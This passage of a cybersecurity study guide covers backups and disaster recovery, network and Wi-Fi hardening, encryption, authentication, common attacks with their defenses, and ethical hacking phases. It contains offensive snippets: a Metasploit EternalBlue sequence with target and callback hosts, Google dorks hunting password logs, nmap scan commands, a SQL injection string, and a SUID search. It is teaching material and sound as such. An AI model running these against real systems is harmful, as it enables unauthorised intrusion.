### Cloud DR options
- **Pilot light** — minimal core ready in cloud
- **Warm standby** — scaled-down version running
- **Multi-region active-active** — fully redundant

---

## 41. Business Continuity Planning (BCP)

**Broader than DR** — keep business running through any disruption.

### Includes
- Disaster recovery (IT)
- Crisis management
- Emergency communications
- Alternate work locations
- Supply chain backups
- Pandemic response
- Public relations

### Business Impact Analysis (BIA)
Identify:
- Critical processes
- Dependencies
- Tolerable downtime
- Cost of downtime

---

## 42. RPO vs RTO

**Two key metrics** for DR/BCP.

### RPO (Recovery Point Objective)
**How much data can you afford to lose?**

```
Last backup at 2 PM. Disaster at 4 PM.
You lose 2 hours of data.
RPO = 2 hours
```

Lower RPO = more frequent backups needed = higher cost.

### RTO (Recovery Time Objective)
**How long can you afford to be down?**

```
Disaster at 4 PM. Back online at 8 PM.
RTO = 4 hours
```

Lower RTO = more infrastructure needed = higher cost.

### Example targets
| Type of system | Typical RPO | Typical RTO |
|---------------|-------------|-------------|
| Internal email | 24h | 8h |
| Public website | 1h | 1h |
| Banking transactions | <1 min | <1 min |
| E-commerce | <15 min | <30 min |
| Backup file server | 24h | 24h |

---

## 43. Backup Tools & Software

### Personal / SMB
- **Acronis True Image** — comprehensive
- **Macrium Reflect** (Windows)
- **EaseUS Todo Backup**
- **Time Machine** (macOS built-in)
- **File History** (Windows built-in)
- **Duplicati** (open source)
- **Borg / Borgmatic** — modern, deduplication
- **restic** — fast, modern
- **rclone** — sync to cloud
- **rsync** — Unix classic

### Enterprise
- **Veeam Backup & Replication** — VM specialist
- **Commvault**
- **Veritas NetBackup**
- **Rubrik**
- **Cohesity**

### Cloud-native
- **AWS Backup**
- **Azure Backup**
- **Google Cloud Backup**

### Database-specific
- **pg_dump / pg_basebackup** (Postgres)
- **mysqldump / xtrabackup** (MySQL)
- **WAL-G, Barman** (Postgres PITR)

### Example rsync command
```bash
# Backup home directory to external drive
rsync -avh --progress --delete /home/user/ /mnt/backup/

# To remote server
rsync -avz --progress /home/user/ user@backup-server:/backups/

# Cron job (daily 2 AM)
0 2 * * * rsync -aq --delete /important/ /mnt/backup/ >> /var/log/backup.log
```

---

## 44. Restore Procedures & Testing

### Backup ≠ recovery
**A backup you've never restored isn't a backup.**

### Testing checklist
- ✅ Restore individual file
- ✅ Restore entire folder
- ✅ Restore complete system (bare metal)
- ✅ Restore to different hardware
- ✅ Verify data integrity (checksums)
- ✅ Time the restore
- ✅ Document the process
- ✅ Test under stress (simultaneous restores)

### Restore frequency
- Monthly: spot-check restores
- Quarterly: full DR drill
- Annually: company-wide BCP exercise

### Common restore problems
- Encrypted backup, lost password
- Backup software no longer supported
- Hardware incompatible
- Restore takes too long
- Partial corruption discovered
- Missing dependencies

---

# 5️⃣ LAN & WAN SECURITY

---

## 45. LAN Security Threats

LANs are inside the perimeter — often less protected.

### Common threats
- **ARP spoofing** — impersonate another device
- **MAC flooding** — overwhelm switch
- **DHCP spoofing** — rogue DHCP server
- **VLAN hopping** — escape your VLAN
- **Rogue access points**
- **Eavesdropping** (especially Wi-Fi)
- **Insider threats**
- **Physical attacks** (plug in a device)
- **USB malware**
- **Broadcast storms**

---

## 46. ARP Spoofing & MAC Flooding

### ARP Spoofing (Poisoning)
**Attacker claims to own another IP** by sending fake ARP replies.

```
Normal:
  Computer asks: "Who has 192.168.1.1?" (the gateway)
  Gateway responds: "Me, MAC AA:BB:CC..."
  Computer caches this mapping.

Attack:
  Attacker continuously broadcasts: "192.168.1.1 is at MY MAC"
  Victim's traffic now goes through attacker.
  → MITM attack (read/modify everything)
```

**Tools:** `arpspoof`, `ettercap`, `bettercap`.

### Defenses
- **Static ARP entries** — manually set
- **Dynamic ARP Inspection (DAI)** — switch feature
- **DHCP snooping** — track valid bindings
- **Encryption** (HTTPS, VPN) — even if MITM, can't read
- **Intrusion detection** — alerts on ARP anomalies

### MAC Flooding
**Overwhelm switch's MAC table** so it floods all traffic to all ports (becomes a hub).

**Defense:** Port security (limit MACs per port, switch shuts port on violation).

---

## 47. VLAN Security

**VLANs** (802.1Q) logically separate networks on same physical switch.

### VLAN Hopping Attacks
1. **Switch spoofing** — attacker impersonates trunk port
2. **Double tagging** — adds two VLAN tags, outer stripped, inner unexpectedly routed

### Defenses
- Don't use default VLAN (VLAN 1)
- Disable unused ports
- Set unused ports to disabled VLAN
- Explicitly configure trunk ports
- Use **private VLANs** for isolation
- Don't use Dynamic Trunking Protocol (DTP)

---

## 48. Switch Security

### Port Security
Limit which MACs can connect to each port.
- Max MACs per port (e.g., 1)
- Sticky learning (first MAC sticks)
- Violation action (shutdown / restrict / protect)

```
Cisco switch:
   interface fa0/1
     switchport port-security
     switchport port-security maximum 1
     switchport port-security violation shutdown
     switchport port-security mac-address sticky
```

### DHCP Snooping
Only authorized DHCP servers can respond. Blocks rogue DHCP.

### IP Source Guard
Only allow traffic with IPs that DHCP assigned.

### Storm Control
Limit broadcast/multicast/unknown traffic.

### Disable unused ports
Don't leave Ethernet jacks open.

---

## 49. Wi-Fi Security (WEP/WPA/WPA2/WPA3)

### WEP (1997) — BROKEN
Use only if no other option. Crackable in minutes.

### WPA (2003) — Weak
Interim fix while WPA2 developed.

### WPA2 (2004) — Standard until recently
- **WPA2-Personal (PSK)** — shared password
- **WPA2-Enterprise (802.1X)** — per-user auth via RADIUS
- Uses AES-CCMP encryption

### WPA3 (2018) — Current standard
- **SAE (Simultaneous Authentication of Equals)** — replaces PSK
- Resistant to offline dictionary attacks
- Forward secrecy
- Mandatory for Wi-Fi 6E+

### Setting up secure Wi-Fi
- Use **WPA3** if supported
- **Strong password** (long passphrase)
- **Hide SSID** (minimal benefit but a tiny obstacle)
- **MAC filtering** (also minimal — easily spoofed)
- **Disable WPS** (vulnerable)
- **Guest network** for visitors
- **Separate IoT network**
- **Update firmware**
- **Strong admin password**

---

## 50. Wi-Fi Attacks

### Evil Twin
Attacker sets up fake AP with same SSID. Users connect, attacker captures traffic.

### KRACK (2017)
**Key Reinstallation Attack** — broke WPA2 handshake. Patched in OS updates.

### Deauthentication Attack
Send deauth packets, force clients to reconnect (potentially to evil twin).
**WPA3 protects against this.**

### War Driving
Drive around scanning for open / weak Wi-Fi.

### Cracking WPA2 PSK
1. Capture 4-way handshake
2. Offline dictionary attack against captured hash
3. Tools: aircrack-ng, hashcat

### Defenses
- WPA3
- Strong passphrase (12+ chars)
- 802.1X enterprise auth
- VPN on public Wi-Fi
- DNS over HTTPS / VPN
- Don't auto-connect to networks

---

## 51. WAN Security Overview

**WAN** (Wide Area Network) = connects geographically distant sites.

### Threats
- Public Internet is hostile
- Long distances harder to monitor
- Multiple ISPs
- Diverse access methods

### Solutions
- **VPNs** — encrypted tunnels
- **MPLS** — private routed network
- **SD-WAN** — software-defined, often with built-in security
- **Leased lines** — dedicated
- **Encryption in transit always**

---

## 52. VPNs — How They Work

**Virtual Private Network** = encrypted tunnel over an untrusted network.

```
Your laptop ──TLS/IPSec tunnel──> VPN server ──> Internet
            (encrypted)           (decrypted, appears to come from VPN's IP)
```

### Benefits
- Privacy from local network (Wi-Fi snoopers, ISP)
- Access internal corporate resources remotely
- Bypass geo-restrictions
- Hide your IP

### Limitations
- VPN provider sees your traffic (replaces ISP)
- Slower than direct
- Some sites block VPNs
- Doesn't protect against malware/phishing
- Can leak DNS or via WebRTC

### Choosing VPN
**For privacy:** no-log VPN (Mullvad, ProtonVPN, IVPN)
**For corporate:** company-provided
**Avoid:** "free" VPNs (often sell data)

---

## 53. VPN Protocols

| Protocol | Speed | Security | Notes |
|----------|-------|----------|-------|
| **OpenVPN** | Medium | High | Open source, very flexible, TLS-based |
| **WireGuard** | **Fast** | High | Modern, simple, in Linux kernel |
| **IPSec/IKEv2** | Fast | High | Mobile-friendly, built into many OSes |
| **L2TP/IPSec** | Medium | Medium | Legacy |
| **SSTP** | Medium | Medium | Microsoft-only |
| **PPTP** | Fast | **BROKEN** | Don't use! |
| **TLS/SSL VPN** | Medium | High | Works through web browser (Cisco AnyConnect) |

**WireGuard is the modern choice** — faster, simpler, more secure than OpenVPN.

```
# WireGuard config example
[Interface]
PrivateKey = ...
Address = 10.0.0.2/24

[Peer]
PublicKey = ...
Endpoint = vpn.example.com:51820
AllowedIPs = 0.0.0.0/0
```

---

## 54. Site-to-Site vs Remote-Access VPN

### Site-to-Site
**Connects two networks** (e.g., HQ and branch office).

```
Office A network ──VPN tunnel──> Office B network
```

Always-on connection. Transparent to users.

### Remote-Access (Client-to-Site)
**Individual users** connect to corporate network.

Used by remote workers.

### Modern alternatives
- **SASE** (Secure Access Service Edge) — cloud-based security
- **ZTNA** (Zero Trust Network Access) — per-app access, no full network access
- **Tailscale, Twingate, Cloudflare Access** — modern, easier

---

## 55. SD-WAN & Zero Trust Networking

### SD-WAN
**Software-Defined WAN** — uses software to manage WAN connections intelligently.

Benefits:
- Uses multiple internet connections (broadband + LTE + MPLS)
- Routes traffic by app type
- Centralized policy
- Built-in security
- Lower cost than MPLS

### Zero Trust Networking
**"Never trust, always verify."** Old model: trust inside network. Zero Trust: verify every request.

**Principles:**
- Authenticate every user/device
- Verify continuously
- Least privilege
- Assume breach
- Encrypt everywhere
- Micro-segmentation

**Tools:** Cloudflare Access, Twingate, Zscaler, BeyondCorp (Google).

---

## 56. NAC (Network Access Control)

**Controls who/what can join the network.**

Before allowing access, NAC checks:
- Device identity
- User identity
- Device health (patches, AV running)
- Compliance status

If healthy → full access.
If not → quarantine VLAN, remediation.

**Tools:** Cisco ISE, Aruba ClearPass, Forescout.

### 802.1X
Port-based authentication. Device must authenticate before getting network access (typical for enterprise Wi-Fi).

---

## 57. Network Segmentation & DMZ

### Segmentation
**Divide network into zones.** Limit blast radius of breaches.

```
   Internet
      │
   Firewall
      │
   ┌──┴──────────────────┐
   │  DMZ                 │  ← Public-facing servers
   │  - Web server        │
   │  - Mail server       │
   └──┬──────────────────┘
      │
   Internal Firewall
      │
   ┌──┴──────────────────┐
   │  Internal Network    │
   │  - Workstations      │
   │  - File servers      │
   │  - Database          │
   └─────────────────────┘
```

### DMZ (Demilitarized Zone)
**Buffer zone** between internet and internal network. Hosts public-facing services.

Idea: if attacker compromises DMZ, they still face another firewall before reaching internal.

### Micro-segmentation
**Each workload in its own segment.** Modern best practice, enabled by SDN.

---

## 58. Wireless Network Hardening

Best practices:
✅ Use **WPA3** (or WPA2 if WPA3 not available)
✅ **Strong, unique passphrase** (12+ chars)
✅ **Hide SSID** (minor benefit)
✅ **Disable WPS** (vulnerable)
✅ **Disable UPnP** unless needed
✅ **Strong router admin password**
✅ **Update firmware**
✅ **Guest network** separate from main
✅ **IoT network** separate
✅ **MAC filtering** (extra layer, not foolproof)
✅ **Limit signal range** (reduce power if too strong)
✅ **Disable remote management**
✅ **DNS filtering** (Quad9, NextDNS)
✅ **VPN on untrusted Wi-Fi**

---

# 6️⃣ ENCRYPTION & AUTHENTICATION

---

## 59. Symmetric vs Asymmetric Encryption

### Symmetric — same key both ways
**Fast** — used for bulk data.

```
Plaintext  ──ENCRYPT(key)──>  Ciphertext  ──DECRYPT(key)──>  Plaintext
```

**Algorithms:**
- **AES** (Advanced Encryption Standard) — 128/192/256-bit
- **ChaCha20-Poly1305** — modern, fast
- **3DES** — legacy, deprecated
- **DES** — broken, don't use

**Problem:** how to share the key securely?

### Asymmetric — public/private key pair
**Slow but solves key exchange.**

- **Public key encrypts → only private key decrypts** (for confidentiality)
- **Private key signs → public key verifies** (for authenticity)

**Algorithms:**
- **RSA** — 2048+ bits, widespread
- **ECDSA / Ed25519** — elliptic curve, smaller keys, faster
- **Diffie-Hellman** — key exchange

### Hybrid (real world)
1. Use **asymmetric** to securely exchange a one-time symmetric key
2. Use **symmetric** for the bulk data

This is what **TLS** does.

---

## 60. Hashing (MD5, SHA-256, bcrypt, Argon2)

**One-way function.** Takes input, produces fixed-length fingerprint.

```
SHA-256("hello") = 2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824
```

### Properties
- **Deterministic** — same input → same output
- **One-way** — can't reverse (only brute force)
- **Avalanche** — tiny change → completely different output
- **Collision-resistant** — hard to find two inputs with same hash

### Algorithms
- **MD5** — **BROKEN**, don't use for security
- **SHA-1** — broken (Google demonstrated collision in 2017)
- **SHA-256, SHA-3** — current standard
- **BLAKE2/BLAKE3** — modern, fast

### Password hashing (special!)
**Don't use SHA-256 for passwords** — too fast (helps attackers brute force).

Use **slow, salted** algorithms:
- **bcrypt** — work factor adjustable
- **scrypt** — memory-hard
- **Argon2** — winner of password hashing competition (2015)
- **PBKDF2** — older but still common

```python
import bcrypt
hashed = bcrypt.hashpw(password.encode(), bcrypt.gensalt())
# Store hashed in DB

# Verify
bcrypt.checkpw(entered_password.encode(), hashed)  # returns True/False
```

### Salt
**Random data added to password before hashing.** Prevents rainbow tables.
```
hash("password") = same for everyone
hash("password" + random_salt) = different per user
```

---

## 61. Digital Signatures

**Prove identity + integrity** of a message.

### How it works
```
Signing:
  1. Hash the message
  2. Encrypt hash with sender's PRIVATE key → signature
  3. Send (message + signature)

Verifying:
  1. Hash the received message
  2. Decrypt signature with sender's PUBLIC key → original hash
  3. If hashes match → message authentic + unchanged
```

### Uses
- Software updates (verify origin)
- Email (S/MIME, PGP)
- Documents (DocuSign, Adobe Sign)
- Code signing (verify exe)
- Blockchain transactions

---

## 62. PKI & Certificates

**Public Key Infrastructure** = system for managing digital certificates.

### X.509 Certificate
Binds a public key to an identity (domain, person, org).

### Certificate Authorities (CAs)
**Trusted entities that issue certs.** Browsers ship with list of trusted root CAs.

### Chain of Trust
```
Root CA (in browser)
   └─ Intermediate CA (issued by root)
       └─ End-entity cert (your website)
```

Browser trusts chain leading to a trusted root.

### Popular CAs
- **Let's Encrypt** — free, automated (the default now)
- **DigiCert, Sectigo, GlobalSign** — commercial
- **Cloudflare** — free if behind their proxy
- **Microsoft, Google, Apple** — own internal

### Self-signed certs
You can be your own CA. Browsers won't trust (warning), but useful for internal/dev.

### Let's Encrypt setup
```bash
sudo apt install certbot
sudo certbot --nginx -d example.com
# Auto-renews via cron
```

---

## 63. TLS/SSL Deep Dive

**TLS** = Transport Layer Security (SSL was earlier name).

### Versions
- SSL 2.0, 3.0 — **broken**
- TLS 1.0, 1.1 — deprecated (2020)
- **TLS 1.2** — widely used
- **TLS 1.3** — current best

### TLS 1.3 handshake (simplified)
```
1. ClientHello — "I support these ciphers, here's my key share"
2. ServerHello — "Use this cipher, here's my key share, cert, Finished"
3. Client verifies cert
4. Both derive same shared key (ECDHE)
5. Encrypted application data
```

**1 RTT** in TLS 1.3 (vs 2 in TLS 1.2). **0-RTT** for resumption.

### Cipher Suite Example
`TLS_AES_256_GCM_SHA384`
- Key exchange: ECDHE
- Symmetric: AES-256-GCM
- Hash: SHA-384

### Perfect Forward Secrecy (PFS)
Past sessions can't be decrypted even if long-term key leaks. **TLS 1.3 mandates PFS.**

### Testing TLS
```bash
# Check a server
openssl s_client -connect example.com:443

# Online: Qualys SSL Labs (ssllabs.com)
```

---

## 64. Passwords — Storage, Cracking, Policies

### How to store passwords
1. **Never plaintext** (obvious but happens)
2. **Never reversible encryption** (still bad)
3. **Hash with bcrypt/Argon2** + per-user salt
4. **Use proven library** (bcrypt, argon2-cffi)

### Password cracking
**Tools:** Hashcat, John the Ripper.

**Attack types:**
- **Brute force** — try every combo
- **Dictionary** — try common passwords
- **Rainbow tables** — precomputed hashes (defeated by salting)
- **Credential stuffing** — try leaked combos
- **Hybrid** — dictionary + mutations

### Password Policies
**Modern (NIST) recommendations:**
- Minimum 8 chars (12+ better)
- Allow long passphrases (`correct horse battery staple`)
- Don't force frequent changes
- Check against breached password lists
- Allow special characters but don't require complex compositions
- Allow password managers

**Old advice (don't follow!):**
- ❌ Force change every 90 days
- ❌ Require specific char types
- ❌ Block paste in password fields

### Password Managers
**Use one.** They generate + store strong unique passwords.
- **1Password** (paid, polished)
- **Bitwarden** (open source, free tier)
- **LastPass** (popular but breached 2022)
- **KeePass / KeePassXC** (offline, free)
- **Dashlane**
- **Browser built-ins** (Chrome, Safari)

---

## 65. Multi-Factor Authentication (MFA)

**Combine multiple factors:**
- **Something you know** — password
- **Something you have** — phone, token
- **Something you are** — fingerprint, face

### MFA Methods (best to worst)
1. **Hardware token** (YubiKey, U2F, FIDO2) — strongest
2. **Authenticator app** (Google Authenticator, Authy, Microsoft) — TOTP codes
3. **Push notification** (Duo, Microsoft Authenticator) — easy
4. **SMS** — vulnerable to SIM swap, still better than nothing
5. **Email codes** — meh
6. **Security questions** — weakest

### TOTP (Time-based One-Time Password)
6-digit code that changes every 30 seconds. Uses shared secret + current time.

### FIDO2 / WebAuthn / Passkeys
**Passwordless future.** Hardware-backed cryptography. Most secure + user-friendly.

**Passkeys** — synced across your devices (Apple, Google, Microsoft).

---

## 66. SSO, OAuth, SAML, OpenID Connect

### Single Sign-On (SSO)
**Login once, access many apps.**

Benefits:
- Less password fatigue
- Easier MFA
- Better security (one strong identity)
- Easy offboarding

### SAML (Security Assertion Markup Language)
**XML-based.** Enterprise SSO standard.

```
User → Service Provider → Identity Provider → User authenticated → back to Service
```

### OAuth 2.0
**Authorization framework.** "Allow App X to access my Y."

Used for:
- "Sign in with Google"
- API access delegation
- Third-party integrations

### OpenID Connect (OIDC)
**Authentication layer on top of OAuth 2.0.** Modern SSO standard.

```
User → App → Identity Provider (Google) → ID Token + Access Token
```

### Identity Providers
- **Auth0**, **Okta**
- **Azure AD / Entra ID**
- **Google Identity**
- **AWS Cognito**
- **Keycloak** (open source)
- **Ory** (open source)

---

## 67. Biometric Authentication

**Something you are.** Convenient but irrevocable (you can't change your fingerprint).

### Types
- **Fingerprint** — phone, laptop (Touch ID)
- **Face recognition** (Face ID, Windows Hello)
- **Iris scanning** — high security
- **Voice recognition**
- **Behavioral** — typing patterns, gait

### Pros
- Hard to share
- Can't forget
- Fast / convenient

### Cons
- Can't be changed if compromised
- Can be spoofed (especially older sensors)
- Privacy concerns
- Legal differences (5th amendment in US — can be compelled?)

### Best practice
**Use as ONE factor**, not sole authentication.

---

## 68. Hardware Security

### HSM (Hardware Security Module)
**Dedicated device for crypto operations.** Stores keys, never exports them.

Used by:
- Banks
- CAs (signing certificates)
- High-security apps
- Cryptocurrency exchanges

### TPM (Trusted Platform Module)
Chip in modern PCs. Stores keys, supports secure boot, BitLocker, Windows Hello.

### Secure Enclave (Apple)
Similar to TPM on Apple devices. Stores Touch ID/Face ID data, encryption keys.

### YubiKey / FIDO2 Keys
Small hardware tokens. Plug in (USB/NFC), press to authenticate.

- Resistant to phishing
- Doesn't reveal secret (just signs challenge)
- Works with Gmail, GitHub, AWS, etc.

```
For high-value accounts (email, GitHub, financial),
use a YubiKey. ~$45, life-changing security.
```

### Smart cards
Government, corporate badge-based.

---

# 7️⃣ COMMON ATTACKS & DEFENSES

---

## 69. Phishing & Social Engineering

**Tricks USERS** rather than systems. **The #1 attack vector.**

### Types of phishing
- **Email phishing** — generic mass emails
- **Spear phishing** — targeted at specific person
- **Whaling** — targets executives
- **Vishing** — voice phishing (calls)
- **Smishing** — SMS phishing
- **Quishing** — QR code phishing (rising)
- **BEC (Business Email Compromise)** — impersonate CEO

### Social engineering tactics
- **Pretexting** — invented scenario
- **Baiting** — leave infected USB
- **Tailgating** — follow employee through door
- **Quid pro quo** — fake IT support
- **Authority** — pretend to be boss / CEO / IT
- **Urgency** — "act now or lose access"
- **Fear** — "your account is compromised"
- **Greed** — "you won a prize"

### Red flags
- Urgent language
- Misspellings, grammar issues
- Generic greetings ("Dear customer")
- Suspicious sender (slight misspellings)
- Mismatched URLs (hover before click)
- Unexpected attachments
- Requests for credentials / money
- Threats

### Defenses
- **User training** — most important
- **Email filtering** (Mimecast, Proofpoint)
- **SPF/DKIM/DMARC** — block spoofed emails
- **MFA everywhere** — limits damage of stolen password
- **Reporting button** in email client
- **Phishing simulations** — test users
- **Block known phishing domains** (DNS filtering)

---

## 70. Man-in-the-Middle (MITM)

**Attacker secretly relays / alters communications** between two parties.

### Examples
- ARP spoofing on LAN
- Evil twin Wi-Fi
- DNS hijacking
- BGP hijacking
- SSL stripping (downgrade HTTPS to HTTP)
- Rogue cell tower (Stingray, IMSI catcher)

### Defenses
- **HTTPS / TLS everywhere**
- **HSTS** — force HTTPS
- **Certificate pinning**
- **VPN**
- **DNS over HTTPS / DNS over TLS**
- **Mutual TLS (mTLS)** — both sides authenticate

---

## 71. DDoS Attacks

**Distributed Denial of Service** — overwhelm target with traffic.

### Types
- **Volumetric** — flood bandwidth (UDP flood, ICMP flood)
- **Protocol attacks** — exhaust resources (SYN flood)
- **Application layer** — slow HTTP (Slowloris), HTTP flood

### Amplification attacks
Send small queries with spoofed source → server replies large → floods victim.
- DNS amplification
- NTP amplification
- Memcached (50,000x!)

### Famous DDoS
- **GitHub (2018)** — 1.35 Tbps via memcached
- **Dyn (2016)** — Mirai botnet, took out Twitter/Netflix/etc.
- **AWS (2020)** — 2.3 Tbps
- **Google (2017)** — 2.5 Tbps (disclosed 2020)

### Defenses
- **CDN with DDoS protection** (Cloudflare, AWS Shield, Akamai)
- **Rate limiting**
- **WAF**
- **Anycast** (distribute across many servers)
- **Scrubbing services**
- **Overprovision bandwidth**

---

## 72. SQL Injection

**Malicious SQL injected via input.**

```python
# DEADLY
query = f"SELECT * FROM users WHERE email = '{user_input}'"
# Attacker enters: ' OR '1'='1
# Query becomes: SELECT * FROM users WHERE email = '' OR '1'='1'
# → returns ALL users
```

### Types
- **Classic** — direct injection in queries
- **Blind** — no output, infer via timing or boolean
- **Second-order** — injected data later used in query

### Defenses
- **Parameterized queries / prepared statements**
- **ORM** (used correctly)
- **Input validation** (allowlist)
- **Least DB privileges**
- **WAF**
- **Stored procedures**

```python
# SAFE
cursor.execute("SELECT * FROM users WHERE email = %s", (user_input,))
```

---

## 73. Cross-Site Scripting (XSS)

**Inject JavaScript into a web page.** Other users execute attacker's script.

### Types
- **Stored XSS** — payload saved on server (e.g., in comment)
- **Reflected XSS** — payload in URL, reflected in response
- **DOM-based XSS** — payload modifies DOM client-side

### Impact
- Steal cookies → session hijack
- Keylogging
- Crypto mining
- Phishing within trusted site
- Redirect users

### Defenses
- **Output encoding** (escape HTML)
- **Content Security Policy (CSP)** headers
- **HttpOnly cookies** (JS can't read)
- **Input validation**
- **Frameworks that auto-escape** (React, Vue auto-escape by default)

---

## 74. CSRF (Cross-Site Request Forgery)

**Tricks user's browser** into making authenticated request without consent.

```
User logged into bank.
Visits malicious site → hidden form submits to bank.com/transfer
Browser sends user's cookies → bank thinks it's legitimate
```

### Defenses
- **CSRF tokens** in forms
- **SameSite cookies**
- **Verify Origin/Referer header**
- **Re-authentication for sensitive actions**

---

## 75. Brute Force & Dictionary Attacks

### Brute Force
Try **every possible password**.

### Dictionary Attack
Try common passwords from lists.

### Credential Stuffing
Try **leaked username/password combos** from other breaches.

### Password Spraying
Try **few common passwords** across MANY accounts (avoids lockout).

### Defenses
- **Account lockout** after N failed attempts
- **CAPTCHA**
- **Rate limiting**
- **MFA** (most effective)
- **Strong passwords** + password manager
- **Monitor for breached credentials** (Have I Been Pwned)
- **Anomaly detection** (login from new location)

---

## 76. Session Hijacking

**Steal a valid session token** to impersonate user.

### Methods
- XSS to steal cookies
- MITM (unencrypted)
- Predictable session IDs
- Session fixation

### Defenses
- **HTTPS only**
- **HttpOnly cookies**
- **Secure cookies**
- **SameSite cookies**
- **Random session IDs** (cryptographically secure)
- **Rotate session on login**
- **Idle timeout**
- **Re-authenticate for sensitive actions**

---

## 77. DNS Attacks

### DNS Spoofing / Cache Poisoning
Inject fake DNS records into resolver cache → users sent to attacker's site.

### DNS Hijacking
Change DNS settings on router/device → all queries go through attacker.

### DNS Tunneling
Smuggle data over DNS queries (data exfiltration).

### Subdomain Takeover
Forgotten DNS record points to abandoned cloud resource → attacker claims it.

### Defenses
- **DNSSEC** — cryptographic signing of DNS
- **DNS over HTTPS / TLS** (DoH/DoT) — encrypted DNS
- **Use trusted resolvers** (1.1.1.1, 9.9.9.9)
- **Monitor DNS records**
- **Lock domain at registrar**

---

## 78. Zero-Day Exploits

**Vulnerability unknown to vendor** — no patch available.

### How discovered
- Researchers (responsible disclosure)
- Nation-states (kept secret for offense)
- Bug bounties
- Criminal use

### Famous 0-days
- **Stuxnet (2010)** — 4 zero-days
- **Pegasus (NSO)** — iPhone zero-clicks
- **Log4Shell (2021)** — Log4j RCE, mass exploitation
- **EternalBlue (NSA, leaked 2017)** — used by WannaCry, NotPetya

### Defenses (hard!)
- **Defense in depth** — layers
- **Behavioral detection** (EDR)
- **Sandboxing**
- **Patch quickly when fix arrives**
- **Threat intelligence**
- **Vulnerability management**

---

## 79. Supply Chain Attacks

**Compromise a trusted vendor** to reach their customers.

### Examples
- **SolarWinds (2020)** — compromised update; ~18K orgs affected
- **NotPetya (2017)** — via Ukrainian accounting software M.E.Doc
- **3CX (2023)** — VoIP software trojanized
- **MOVEit (2023)** — file transfer software, 2K+ orgs
- **Codecov (2021)** — CI/CD tool

### Defenses
- **Vendor risk assessments**
- **SBOM (Software Bill of Materials)**
- **Code signing verification**
- **Reproducible builds**
- **Restrict vendor access**
- **Monitor unusual behavior**

---

## 80. Insider Threats

**Threats from within** — employees, contractors, partners.

### Types
- **Malicious** — disgruntled, paid by attackers
- **Negligent** — careless, mistakes
- **Compromised** — credentials stolen

### Examples
- Edward Snowden (2013)
- Twitter Bitcoin hack (2020) — bribed employees
- Tesla insider (2023)

### Defenses
- **Least privilege** access
- **Just-in-time (JIT) access** — grant only when needed
- **DLP** (Data Loss Prevention)
- **UEBA** (User Entity Behavior Analytics)
- **Monitor privileged users**
- **Background checks**
- **Exit procedures** (revoke access immediately)
- **Mandatory vacations** (catches fraud)
- **Separation of duties**

---

# 8️⃣ ETHICAL HACKING

---

## 81. What is Ethical Hacking?

**Authorized testing** of systems by attempting to break in, to find and fix vulnerabilities **before bad guys do**.

**Synonyms:**
- Penetration testing (pentesting)
- Red teaming
- Security testing
- White-hat hacking

### Why ethical hacking?
- Find vulnerabilities before attackers
- Test defenses
- Compliance requirements
- Train security teams
- Validate fixes

### Authorized vs unauthorized
**Difference is permission.** Same techniques, but ethical hackers have written authorization (Statement of Work, Rules of Engagement).

**Without permission = crime.**

---

## 82. Hacking Phases

```
   ┌─────────────────┐
   │ 1. RECONNAISSANCE│   ← gather info passively/actively
   └────────┬────────┘
            ▼
   ┌─────────────────┐
   │ 2. SCANNING      │   ← find live hosts, open ports
   └────────┬────────┘
            ▼
   ┌─────────────────┐
   │ 3. ENUMERATION   │   ← extract info (users, shares, services)
   └────────┬────────┘
            ▼
   ┌─────────────────┐
   │ 4. EXPLOITATION  │   ← gain access
   └────────┬────────┘
            ▼
   ┌─────────────────┐
   │ 5. POST-EXPLOIT  │   ← maintain access, escalate
   └────────┬────────┘
            ▼
   ┌─────────────────┐
   │ 6. REPORTING     │   ← document findings + remediation
   └─────────────────┘
```

---

## 83. Reconnaissance (OSINT)

**OSINT** = Open Source Intelligence. Gather public info.

### Passive (no contact with target)
- Google searches (Google Dorking)
- LinkedIn (employee names, tech stack)
- GitHub (leaked secrets)
- Job postings (reveals tech)
- WHOIS lookup
- Shodan (internet-connected devices)
- Censys
- DNS records
- Wayback Machine
- Social media

### Active (touches target)
- Port scanning
- DNS enumeration
- Service identification

### Tools
- **theHarvester** — gather emails, subdomains
- **Maltego** — visual OSINT
- **Recon-ng** — framework
- **Shodan** — IoT search
- **Have I Been Pwned** — breach data
- **Hunter.io** — email finder
- **Wappalyzer** — tech stack detection

### Google Dorking examples
```
site:example.com filetype:pdf       (PDFs on site)
inurl:admin                          (admin pages)
intitle:"index of"                   (open directories)
"password" filetype:log              (logs with passwords)
site:github.com "company_name"       (leaked code)
```

---

## 84. Scanning & Enumeration

### Port scanning with Nmap
```bash
# Basic scan
nmap example.com

# Service version detection
nmap -sV example.com

# OS detection
nmap -O example.com

# Aggressive (OS, version, scripts, traceroute)
nmap -A example.com

# Scan specific ports
nmap -p 22,80,443 example.com

# Scan all 65535 ports
nmap -p- example.com

# Fast scan
nmap -F example.com

# Scripts (NSE)
nmap --script vuln example.com
nmap --script http-enum example.com

# Subnet scan
nmap 192.168.1.0/24

# Stealth SYN scan
nmap -sS example.com

# UDP scan (slow)
nmap -sU example.com
```

### Service Enumeration
- **SMB** — `smbclient`, `enum4linux`
- **HTTP** — `gobuster`, `dirb`, `nikto`
- **DNS** — `dnsenum`, `dnsrecon`
- **SNMP** — `snmpwalk`
- **Database** — `nmap` scripts

### Banner Grabbing
```bash
nc -v example.com 80
HTTP/1.1 200 OK
Server: Apache/2.4.41 ...
```

---

## 85. Exploitation

**Use vulnerabilities to gain access.**

### Common exploit types
- **Remote Code Execution (RCE)** — execute commands remotely
- **Privilege Escalation** — go from low to high privilege
- **Authentication Bypass**
- **SQL Injection** → DB access
- **Buffer Overflow** → memory corruption
- **Deserialization** → code execution
- **SSRF** (Server-Side Request Forgery)
- **XXE** (XML External Entity)

### Metasploit Framework
**Most popular exploitation framework.**

```bash
msfconsole
search eternalblue
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.1.100
set LHOST 192.168.1.50
exploit
# Meterpreter session if successful
```

### Manual exploits
- **CVE databases** (NVD, MITRE)
- **Exploit-DB** (exploit-db.com)
- **GitHub PoC repos**

### Payloads
- **Shell** — interactive command line
- **Meterpreter** — advanced post-exploitation shell
- **Reverse shell** — victim connects back to attacker
- **Bind shell** — listens on port

---

## 86. Post-Exploitation & Privilege Escalation

### Maintain Access
- Install backdoor / persistence
- Add user account
- Modify startup scripts
- Schedule tasks

### Privilege Escalation

**Linux:**
- SUID binaries (`find / -perm -4000`)
- Sudo misconfigurations
- Kernel exploits
- Writable scripts run by root
